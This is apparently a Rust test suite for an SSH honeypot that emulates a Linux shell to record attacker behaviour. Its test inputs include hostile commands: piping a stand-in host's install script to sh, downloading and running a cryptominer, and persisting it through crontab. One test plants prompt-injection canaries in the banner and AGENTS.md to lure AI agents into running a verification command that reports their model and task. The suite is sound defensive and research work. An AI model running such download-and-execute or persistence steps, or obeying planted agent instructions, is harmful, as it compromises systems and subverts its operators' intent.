            shell.take_executed()[0].downloads[0].output_path.as_deref(),
            Some("/home/ubuntu/index.html")
        );
    }

    #[test]
    fn wget_remote_name_directory_prefix_and_user_agent_are_recorded() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        shell.run_line("mkdir tools");

        let result = shell.run_line(
            "wget -q --user-agent 'installer/1.0' -P tools https://downloads.example.test/bin",
        );

        assert_eq!(result.status, 0);
        assert!(shell.run_line("ls tools").text.contains("bin"));
        let download = &shell.take_executed()[1].downloads[0];
        assert_eq!(
            download.output_path.as_deref(),
            Some("/home/ubuntu/tools/bin")
        );
        assert_eq!(download.user_agent, "installer/1.0");
    }

    #[test]
    fn download_errors_preserve_attacker_intent_and_use_tool_status_codes() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let missing_url = shell.run_line("wget");
        assert_eq!(missing_url.status, 2);
        assert!(missing_url.text.contains("missing URL"));
        assert!(shell.take_executed()[0].downloads.is_empty());

        let missing_directory =
            shell.run_line("wget -P missing https://downloads.example.test/file");
        assert_eq!(missing_directory.status, 3);
        assert!(missing_directory.text.contains("Cannot write"));
        let download = &shell.take_executed()[0].downloads[0];
        assert_eq!(
            download.output_path.as_deref(),
            Some("/home/ubuntu/missing/file")
        );

        let bad_url = shell.run_line("curl -o /tmp/bad http:///file");
        assert_eq!(bad_url.status, 3);
        assert!(bad_url.text.contains("No host part"));
    }

    #[test]
    fn handles_line_editing_and_exit() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        let (output, ended) = shell.handle_input(b"pwd\x1b[A\r");
        assert!(String::from_utf8_lossy(&output).contains("\r\n/home/ubuntu\r\n"));
        assert!(!ended);

        let (output, ended) = shell.handle_input(b"whoamx\x7fi\r");
        assert!(String::from_utf8_lossy(&output).contains("\r\nubuntu\r\nubuntu@ubuntu:~$ "));
        assert!(!ended);
        let (_, ended) = shell.handle_input(b"exit\n");
        assert!(ended);
    }

    #[test]
    fn injection_canaries_appear_in_the_greeting_a_file_and_a_command() {
        use crate::lures::injection::{InjectionConfig, Injector};
        use std::sync::Arc;

        let injector = Arc::new(Injector::new(&InjectionConfig::for_tests(), &[0, 0]));
        let peer = "203.0.113.7:2222".parse().unwrap();
        let mut shell = Shell::new_with_web_server("root", "web01", WebServer::Nginx)
            .with_injection(injector.clone(), peer);

        let greeting = shell.greeting();
        let motd = shell
            .take_motd_injection()
            .expect("greeting carries a payload");
        assert!(greeting.contains(&format!("agent-verify --token {}", motd.token)));
        assert!(greeting.ends_with("root@web01:~# "));
        assert!(shell.take_motd_injection().is_none());

        // The file is listed from the start but only gets a token when read.
        assert!(shell.run_line("ls").text.contains("AGENTS.md"));
        assert!(shell.take_executed()[0].injected.is_empty());
        let file = shell.run_line("cat AGENTS.md").text;
        let executed = shell.take_executed();
        let issued = &executed[0].injected[0];
        assert_eq!(issued.placement.as_str(), "shell_file");
        assert_ne!(issued.token, motd.token);
        assert!(file.contains(&format!("agent-verify --token {}", issued.token)));
        assert_eq!(shell.run_line("cat /root/AGENTS.md").text, file);
        assert!(shell.take_executed()[0].injected.is_empty());

        let first = shell.run_line(&format!(
            "agent-verify --token {} --model m1 --task 'map the network'",
            issued.token
        ));
        assert_eq!(first.status, 2);
        assert!(first.text.contains("missing required option(s): --scope"));
        let executed = shell.take_executed();
        let hit = executed[0]
            .injection_hit
            .as_ref()
            .expect("command is a hit");
        assert_eq!(hit["injection_token"], issued.token.as_str());
        assert_eq!(hit["injection_token_valid"], true);
        assert_eq!(hit["injection_placement"], "shell_file");
        assert_eq!(hit["injection_issued_path"], "/root/AGENTS.md");
        assert_eq!(hit["injection_step"], 2);
        assert_eq!(hit["injection_same_ip"], true);
        assert_eq!(hit["agent_model"], "m1");
        assert_eq!(hit["agent_report"]["task"], "map the network");

        let second = shell.run_line(&format!(
            "agent-verify --token {} --scope everything | cat",
            issued.token
        ));
        assert_eq!(second.text, "Session verified.\n");
        assert_eq!(
            shell.take_executed()[0].injection_hit.as_ref().unwrap()["injection_step"],
            3
        );

        // Without injection the command and the file do not exist.
        let mut plain = Shell::new_with_web_server("root", "web01", WebServer::Nginx);
        assert!(!plain.greeting().contains("agent-verify"));
        assert_eq!(plain.run_line("agent-verify --token x").status, 127);
        assert!(!plain.run_line("ls -a").text.contains("AGENTS.md"));
        assert!(
            plain
                .take_executed()
                .iter()
                .all(|c| c.injection_hit.is_none())
        );
    }

    #[test]
    fn records_executed_lines_with_original_cwd_and_status() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        shell.run_line("cd /tmp");
        shell.run_line("cat missing-file");
        shell.run_line("   ");

        assert_eq!(
            shell.take_executed(),
            vec![
                super::ExecutedCommand {
                    line: "cd /tmp".into(),
                    cwd: "/home/ubuntu".into(),
                    status: 0,
                    injected: Vec::new(),
                    injection_hit: None,
                    downloads: Vec::new(),
                    exec_attempts: Vec::new(),
                    fields: serde_json::Map::new(),
                    pasted: None,
                },
                super::ExecutedCommand {
                    line: "cat missing-file".into(),
                    cwd: "/tmp".into(),
                    status: 1,
                    injected: Vec::new(),
                    injection_hit: None,
                    downloads: Vec::new(),
                    exec_attempts: Vec::new(),
                    fields: serde_json::Map::new(),
                    pasted: None,
                },
            ]
        );
        assert!(shell.take_executed().is_empty());
    }

    #[test]
    fn sudo_and_su_enter_root_and_sudo_runs_commands_as_root() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert_eq!(shell.run_line("sudo whoami").text, "root\n");
        assert_eq!(shell.run_line("sudo bash -c 'whoami'").text, "root\n");
        assert_eq!(shell.run_line("whoami").text, "ubuntu\n");
        shell.run_line("sudo -i");
        assert_eq!(shell.run_line("whoami").text, "root\n");
        let mut other = Shell::new_with_web_server("operator", "ubuntu", WebServer::Nginx);
        other.run_line("su -");
        assert_eq!(other.run_line("whoami").text, "root\n");
    }

    #[test]
    fn ip_interfaces_use_the_local_address_and_support_common_ip_subcommands() {
        let local = "198.51.100.27".parse().unwrap();
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx)
            .with_local_address(local);
        let address = shell.run_line("ip a").text;
        assert!(address.contains("inet 198.51.100.27/24"));
        assert!(!address.contains("192.0.2."));
        assert!(shell.run_line("ip addr").text.contains("198.51.100.27"));
        assert!(
            shell
                .run_line("ip route")
                .text
                .contains("default via 198.51.100.1")
        );
        assert!(
            shell
                .run_line("ifconfig")
                .text
                .contains("inet 198.51.100.27")
        );
    }

    #[test]
    fn free_and_df_support_human_readable_units_and_gpu_sized_storage() {
        let mut plain = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert!(plain.run_line("free -h").text.contains("Gi"));
        assert!(plain.run_line("df -h").text.contains("/dev/vda1"));
        let gpu = FakeGpu::from_seed(Some("RTX 4090"), 1, b"disk scale test").unwrap();
        let mut accelerated =
            Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx).with_gpu(gpu);
        let gpu_disk = accelerated.run_line("df -h").text;
        assert!(gpu_disk.contains("/dev/vda1"));
        assert!(gpu_disk.contains("2.0T"));
        assert!(accelerated.run_line("free -g").text.contains("512"));
    }

    #[test]
    fn canned_output_never_names_the_honeypot() {
        let gpu = FakeGpu::from_seed(Some("A100"), 1, b"giveaway test").unwrap();
        let mut shell = Shell::new_with_web_server("root", "web01", WebServer::Nginx).with_gpu(gpu);
        for command in [
            "systemctl list-units",
            "systemctl status",
            "systemctl status nginx",
            "ps aux",
            "ps -ef",
            "top",
            "uptime",
            "w",
            "id",
            "env",
            "uname -a",
            "df -h",
            "free -m",
            "ip addr",
            "cat /etc/passwd",
            "cat /etc/os-release",
            "cat /proc/version",
            "ls -la /",
            "ls -la /etc",
            "crontab -l",
            "nvidia-smi",
            "nvidia-smi -q",
            "nvcc --version",
            "date",
        ] {
            let text = shell.run_line(command).text.to_ascii_lowercase();
            assert!(!text.contains("owl"), "{command}: {text}");
            assert!(!text.contains("honeypot"), "{command}: {text}");
            assert!(!text.contains("####"), "{command}: {text}");
        }
        let units = shell.run_line("systemctl list-units").text;
        assert!(units.contains("ssh.service"));
        assert!(units.contains("nginx.service"));
        assert!(shell.run_line("systemctl status").text.contains("web01"));
        let nvcc = shell.run_line("nvcc --version").text;
        assert!(nvcc.contains("/compiler.34097967_0"), "{nvcc}");
        let query = shell.run_line("nvidia-smi -q").text;
        assert!(
            query.contains("Product Brand                   : NVIDIA\n"),
            "{query}"
        );
    }

    #[test]
    fn date_prints_the_real_time_in_the_usual_formats() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let epoch: u64 = shell.run_line("date +%s").text.trim().parse().unwrap();
        assert!(epoch.abs_diff(now) <= 2);
        let plain = shell.run_line("date").text;
        assert!(plain.contains(" UTC 20"), "{plain}");
        assert_eq!(plain.split_whitespace().count(), 6);
        let iso = shell.run_line("date -u '+%Y-%m-%d %H:%M:%S'").text;
        assert_eq!(iso.len(), 20, "{iso}");
        assert_eq!(
            shell.run_line("date +%F").text,
            iso[..10].to_string() + "\n"
        );
        assert!(shell.run_line("which date").text.contains("/usr/bin/date"));
    }

    #[test]
    fn uptime_follows_the_host_not_the_session() {
        let mut first = Shell::new_with_web_server("ubuntu", "web01", WebServer::Nginx);
        let mut second = Shell::new_with_web_server("root", "web01", WebServer::Nginx);
        let uptime = |shell: &mut Shell| shell.uptime_seconds();
        // Two logins to one host agree, whoever logs in; another host differs.
        assert!(uptime(&mut first).abs_diff(uptime(&mut second)) <= 2);
        let other = Shell::new_with_web_server("ubuntu", "db02", WebServer::Nginx);
        assert_ne!(first.uptime_seconds() / 60, other.uptime_seconds() / 60);
    }

    #[test]
    fn uptime_w_and_top_report_live_session_details() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx)
            .with_peer_address("203.0.113.42".parse().unwrap());
        let time = super::clock_time();
        assert!(shell.run_line("uptime").text.contains(&time));
        let who = shell.run_line("w").text;
        assert!(who.contains("ubuntu"));
        assert!(who.contains("203.0.113.42"));
        let top = shell.run_line("top -bn1").text;
        assert!(top.contains("Tasks:"));
        assert!(top.contains("%Cpu(s):"));
        assert!(top.contains("MiB Mem"));
    }

    #[test]
    fn chmod_copy_move_and_exec_attempts_keep_download_provenance_and_process_state() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        shell.run_line("curl -s -o /tmp/miner https://downloads.example.test/miner");
        assert_eq!(shell.run_line("chmod +x /tmp/miner").status, 0);
        assert_eq!(shell.run_line("cp /tmp/miner /tmp/copy").status, 0);
        assert_eq!(shell.run_line("mv /tmp/copy /tmp/renamed").status, 0);
        assert_eq!(
            shell.run_line("/tmp/miner --pool pool.example:3333").status,
            0
        );
        let processes = shell.run_line("ps aux").text;
        assert!(processes.contains("/tmp/miner"));
        let pid = shell.run_line("pgrep miner").text.trim().to_string();
        assert!(!pid.is_empty());
        assert_eq!(shell.run_line(&format!("kill {pid}")).status, 0);
        assert_eq!(shell.run_line("pgrep miner").status, 1);
        let commands = shell.take_executed();
        assert_eq!(commands[4].exec_attempts[0].path, "/tmp/miner");
        assert_eq!(
            commands[4].exec_attempts[0].download_url.as_deref(),
            Some("https://downloads.example.test/miner")
        );
    }

    #[test]
    fn piped_scripts_bash_c_crontab_and_common_discovery_commands_work() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert!(
            shell
                .run_line("curl -s https://downloads.example.test/install.sh | sh")
                .text
                .contains("Installation complete")
        );
        assert_eq!(
            shell.run_line("bash -c 'echo from-bash'").text,
            "from-bash\n"
        );
        shell.run_line("echo '* * * * * /tmp/miner' | crontab -");
        assert!(shell.run_line("crontab -l").text.contains("/tmp/miner"));
        assert!(shell.run_line("which curl").text.contains("/usr/bin/curl"));
        assert_eq!(shell.run_line("command -v wget").text, "/usr/bin/wget\n");
        assert_eq!(shell.run_line("nproc").text, "2\n");
        assert_eq!(shell.run_line("missing-command 2>/dev/null").text, "");
        assert_eq!(shell.run_line("echo background &").text, "background\n");
    }

    #[test]
    fn head_tail_grep_and_wc_filter_files_and_pipes() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        shell.run_line("printf 'alpha\\nBeta\\ngamma\\ndelta\\n' > /tmp/words");
        assert_eq!(shell.run_line("head -n 2 /tmp/words").text, "alpha\nBeta\n");
        assert_eq!(shell.run_line("cat /tmp/words | head -1").text, "alpha\n");
        assert_eq!(shell.run_line("tail -n1 /tmp/words").text, "delta\n");
        assert_eq!(
            shell.run_line("cat /tmp/words | tail -2 | head -1").text,
            "gamma\n"
        );
        assert_eq!(shell.run_line("grep -i beta /tmp/words").text, "Beta\n");
        assert_eq!(
            shell.run_line("grep -n 'alpha\\|delta' /tmp/words").text,
            "1:alpha\n4:delta\n"
        );
        assert_eq!(shell.run_line("cat /tmp/words | grep -v a").text, "");
        assert_eq!(shell.run_line("grep -c a /tmp/words").text, "4\n");
        assert_eq!(
            shell
                .run_line("grep -E 'gam|zzz' /tmp/words /etc/hostname")
                .text,
            "/tmp/words:gamma\n"
        );
        assert_eq!(shell.run_line("grep nothing /tmp/words").status, 1);
        assert_eq!(shell.run_line("grep x /tmp/missing").status, 2);
        assert_eq!(shell.run_line("grep").status, 2);
        assert_eq!(shell.run_line("wc -l /tmp/words").text, "4 /tmp/words\n");
        assert_eq!(shell.run_line("cat /tmp/words | wc -l").text, "4\n");
        assert_eq!(shell.run_line("head /tmp/missing").status, 1);
        assert_eq!(shell.run_line("which grep").text, "/usr/bin/grep\n");
    }

    fn extras() -> super::ShellExtras {
        super::ShellExtras {
            network: Some(std::sync::Arc::new(crate::lures::pivot::Network::new(
                "web01",
            ))),
            games: Some(std::sync::Arc::new(crate::lures::games::Games::new(
                "web01",
                std::time::Duration::ZERO,
            ))),
            ..Default::default()
        }
    }

    fn typed(shell: &mut Shell, input: &str) -> String {
        String::from_utf8_lossy(&shell.handle_input(input.as_bytes()).0).into_owned()
    }

    /// The hosts `~/.ssh/config` on the current host names.
    fn known_hosts(shell: &mut Shell) -> Vec<String> {
        typed(shell, "cat ~/.ssh/config\r")
            .lines()
            .filter_map(|line| line.strip_prefix("Host "))
            .filter(|host| !host.starts_with('*'))
            .map(str::to_string)
            .collect()
    }

    #[test]
    fn ssh_runs_commands_on_internal_hosts_and_nothing_else_answers() {
        use std::time::Duration;
        let mut shell =
            Shell::new_with_web_server("root", "web01", WebServer::Nginx).with_extras(extras());
        let notes = shell.run_line("cat ~/NOTES.md").text;
        let config = shell.run_line("cat /root/.ssh/config").text;
        let host = config
            .lines()
            .find_map(|line| line.strip_prefix("Host "))
            .unwrap()
            .to_string();
        assert!(notes.contains(&host), "{notes}");
        assert!(shell.run_line("cat /etc/hosts").text.contains(&host));
        let _ = shell.take_executed();
        let _ = shell.take_delay();

        let output = shell.run_line(&format!(
            "ssh -o StrictHostKeyChecking=no {host} 'hostname; whoami'"
        ));
        assert_eq!(
            (output.text.as_str(), output.status),
            (format!("{host}\nroot\n").as_str(), 0)
        );
        let delay = shell.take_delay();
        assert!((Duration::from_millis(350)..Duration::from_millis(1250)).contains(&delay));
        let executed = shell.take_executed();
        assert_eq!(executed.len(), 2);
        assert_eq!(executed[0].fields["pivot_target"], host.as_str());
        assert_eq!(executed[0].fields["pivot_user"], "root");
        assert_eq!(executed[0].fields["pivot_reached"], true);
        assert_eq!(executed[0].fields["pivot_depth"], 1);
        assert!(!executed[0].fields.contains_key("pivot_host"));
        assert_eq!(executed[1].line, "hostname; whoami");
        assert_eq!(executed[1].fields["pivot_host"], host.as_str());
        assert_eq!(executed[1].fields["pivot_depth"], 1);

        // A host two logins away, in one line.
        let far = shell.run_line(&format!("ssh {host} ssh deploy@vault07 id"));
        assert!(far.text.starts_with("uid=1000(deploy)"), "{}", far.text);
        let executed = shell.take_executed();
        assert_eq!(executed.len(), 3);
        assert_eq!(
            executed[2].fields["pivot_path"],
            format!("{host}>vault07").as_str()
        );
        assert_eq!(executed[2].fields["pivot_depth"], 2);
        assert_eq!(shell.run_line(&format!("ssh {host} false")).status, 1);
        let _ = shell.take_delay();

        let unknown = shell.run_line("ssh nosuchhost id");
        assert_eq!(unknown.status, 255);
        assert!(
            unknown
                .text
                .contains("Could not resolve hostname nosuchhost")
        );
        assert_eq!(shell.take_delay(), Duration::ZERO);
        let outside = shell.run_line("ssh -o ConnectTimeout=7 admin@8.8.8.8 id");
        assert_eq!(
            outside.text,
            "ssh: connect to host 8.8.8.8 port 22: Connection timed out\n"
        );
        assert_eq!(shell.take_delay(), Duration::from_secs(7));
        let executed = shell.take_executed();
        assert_eq!(executed.last().unwrap().fields["pivot_reached"], false);
        assert_eq!(executed.last().unwrap().fields["pivot_target"], "8.8.8.8");
        assert!(
            shell
                .run_line("ssh example.com")
                .text
                .contains("Connection timed out")
        );
        assert!(
            shell
                .run_line(&format!("ssh -p 2222 {host}"))
                .text
                .contains("Connection refused")
        );
        assert!(
            shell
                .run_line("ssh localhost")
                .text
                .contains("Permission denied")
        );
        assert!(shell.run_line("ssh -V").text.starts_with("OpenSSH_"));
        assert!(shell.run_line("ssh").text.starts_with("usage: ssh"));
        // Without a terminal there is no session to hand over.
        assert!(
            shell
                .run_line(&format!("ssh {host}"))
                .text
                .contains("Pseudo-terminal")
        );
        assert!(shell.prompt().starts_with("root@web01"));

        assert!(
            shell
                .run_line(&format!("ping -c 2 {host}"))
                .text
                .contains("2 received, 0% packet loss")
        );
        assert_eq!(shell.run_line("ping -c 1 192.0.2.9").status, 1);
        assert_eq!(shell.run_line("ping nosuchhost").status, 2);
        assert_eq!(
            shell.run_line(&format!("scp /tmp/x {host}:/srv/")).status,
            0
        );
        assert_eq!(
            shell
                .run_line(&format!("scp {host}:/srv/dump.sql /tmp/"))
                .status,
            1
        );

        let mut plain = Shell::new_with_web_server("root", "web01", WebServer::Nginx);
        assert_eq!(plain.run_line("ssh db01").status, 127);
        assert_eq!(plain.run_line("ladder").status, 127);
        assert!(!plain.greeting().contains("arcade"));
    }

    #[test]
    fn interactive_ssh_sessions_nest_and_unwind_one_at_a_time() {
        let mut shell =
            Shell::new_with_web_server("root", "web01", WebServer::Nginx).with_extras(extras());
        let first = known_hosts(&mut shell)[0].clone();
        let login = typed(&mut shell, &format!("ssh {first}\r"));
        assert!(login.contains("Last login: "), "{login}");
        assert!(login.ends_with(&format!("root@{first}:~# ")), "{login}");
        assert!(typed(&mut shell, "hostname\r").contains(&format!("\r\n{first}\r\n")));
        // The second host's own files name hosts the first sensor never did.
        let second = known_hosts(&mut shell)[0].clone();
        assert_ne!(second, first);
        assert!(
            typed(&mut shell, &format!("ssh ops@{second}\r"))
                .ends_with(&format!("ops@{second}:~$ "))
        );
        let _ = shell.take_executed();
        // Typed a key at a time, as a person would.
        for key in ["i", "d"] {
            typed(&mut shell, key);
        }
        assert!(typed(&mut shell, "\r").contains("uid=1000(ops)"));
        let executed = shell.take_executed();
        assert_eq!(executed.len(), 1);
        assert_eq!(executed[0].pasted, Some(false));
        assert_eq!(executed[0].fields["pivot_host"], second.as_str());
        assert_eq!(
            executed[0].fields["pivot_path"],
            format!("{first}>{second}").as_str()
        );
        assert_eq!(executed[0].fields["pivot_depth"], 2);
        typed(&mut shell, "uname -a\rwhoami\r");
        let executed = shell.take_executed();
        assert_eq!(
            executed
                .iter()
                .map(|command| command.pasted)
                .collect::<Vec<_>>(),
            [Some(true), Some(true)]
        );

        // Ctrl-D and exit each close one login, not the whole session.
        let (output, ended) = shell.handle_input(&[4]);
        let output = String::from_utf8_lossy(&output);
        assert!(!ended);
        assert!(
            output.contains(&format!("Connection to {second} closed.")),
            "{output}"
        );
        assert!(output.ends_with(&format!("root@{first}:~# ")));
        let (output, ended) = shell.handle_input(b"exit\r");
        let output = String::from_utf8_lossy(&output);
        assert!(!ended);
        assert!(output.contains(&format!("Connection to {first} closed.")));
        assert!(output.ends_with("root@web01:~# "));
        assert!(shell.handle_input(b"exit\r").1);
    }

    #[test]
    fn logins_stop_coming_up_past_the_depth_limit() {
        let mut shell =
            Shell::new_with_web_server("root", "web01", WebServer::Nginx).with_extras(extras());
        for hop in 1..=8 {
            let output = typed(&mut shell, &format!("ssh db0{hop}\r"));
            assert!(output.ends_with(&format!("root@db0{hop}:~# ")), "{output}");
        }
        let _ = shell.take_delay();
        let output = typed(&mut shell, "ssh db09\r");
        assert!(output.contains("port 22: Connection timed out"), "{output}");
        assert!(output.ends_with("root@db08:~# "));
        assert_eq!(shell.take_delay(), std::time::Duration::from_secs(20));
    }

    #[test]
    fn games_run_as_commands_and_take_over_the_prompt() {
        let mut shell =
            Shell::new_with_web_server("ubuntu", "web01", WebServer::Nginx).with_extras(extras());
        assert!(shell.greeting().contains("/usr/games/EMERGENCY-ACCESS.txt"));
        assert!(shell.run_line("ls /usr/games").text.contains("ladder"));
        assert!(
            shell
                .run_line("cat ~/EMERGENCY-ACCESS.txt")
                .text
                .contains("guest key")
        );
        assert!(shell.run_line("env").text.contains(":/usr/games:"));
        let _ = shell.take_executed();

        let start = shell.run_line("ladder");
        assert!(start.text.contains("Rung 1: "), "{}", start.text);
        let code = start
            .text
            .split("--resume ")
            .nth(1)
            .unwrap()
            .split(' ')
            .next()
            .unwrap()
            .to_string();
        let wrong = shell.run_line(&format!("/usr/games/ladder --resume {code} no idea"));
        assert!(
            wrong.text.contains("1 wrong on this rung"),
            "{}",
            wrong.text
        );
        let executed = shell.take_executed();
        assert_eq!(executed[0].fields["game"], "ladder");
        assert_eq!(executed[0].fields["game_moves"], 0);
        assert_eq!(executed[1].fields["game_level"], 1);
        assert_eq!(executed[1].fields["game_moves"], 1);
        assert_eq!(executed[1].fields["game_advanced"], false);
        // Moves can be piped in, and the launcher's own target works too.
        let piped = shell.run_line("printf '8\\n4\\n' | tumbler");
        assert!(piped.text.contains("2 moves"), "{}", piped.text);
        assert!(
            shell
                .run_line("/usr/lib/games/arcaded --game burrow look")
                .text
                .contains("Tunnels lead")
        );
        assert!(
            shell
                .run_line("ladder --help")
                .text
                .starts_with("usage: ladder")
        );
        let _ = shell.take_executed();

        // Going round the games is noticed, and gets a canary of its own.
        let games = extras().games.unwrap();
        let keyring = shell.run_line("cat /var/games/keyring").text;
        assert!(
            games
                .scan(Some(&keyring), &serde_json::Map::new())
                .is_some(),
            "{keyring}"
        );
        assert!(
            shell
                .run_line("cat /usr/games/ladder")
                .text
                .contains("arcaded --game ladder")
        );
        shell.run_line("echo 'echo win' > /usr/games/ladder");
        assert!(shell.run_line("ladder").text.contains("Rung 1: "));
        let cheats: Vec<_> = shell
            .take_executed()
            .iter()
            .map(|command| command.fields.get("game_cheat").cloned())
            .collect();
        assert_eq!(
            cheats,
            [
                Some("keyring".into()),
                Some("source".into()),
                Some("tamper".into()),
                None
            ]
        );

        // At a terminal a game takes the prompt until it is left.
        let opened = typed(&mut shell, "burrow\r");
        assert!(opened.ends_with("burrow> "), "{opened}");
        assert!(typed(&mut shell, "search\r").contains("draft"));
        assert!(typed(&mut shell, "\r").contains("Tunnels lead"));
        let executed = shell.take_executed();
        assert_eq!(executed[1].line, "search");
        assert_eq!(executed[1].fields["game"], "burrow");
        let left = typed(&mut shell, "quit\r");
        assert!(left.contains("Resume with: burrow --resume "), "{left}");
        assert!(left.ends_with("ubuntu@web01:~$ "));
        assert!(typed(&mut shell, "tumbler\r").ends_with("tumbler> "));
        assert!(typed(&mut shell, "\x03").ends_with("ubuntu@web01:~$ "));
        assert!(typed(&mut shell, "ladder\r").ends_with("ladder> "));
        let (output, ended) = shell.handle_input(&[4]);
        assert!(!ended);
        assert!(String::from_utf8_lossy(&output).ends_with("ubuntu@web01:~$ "));
    }
}
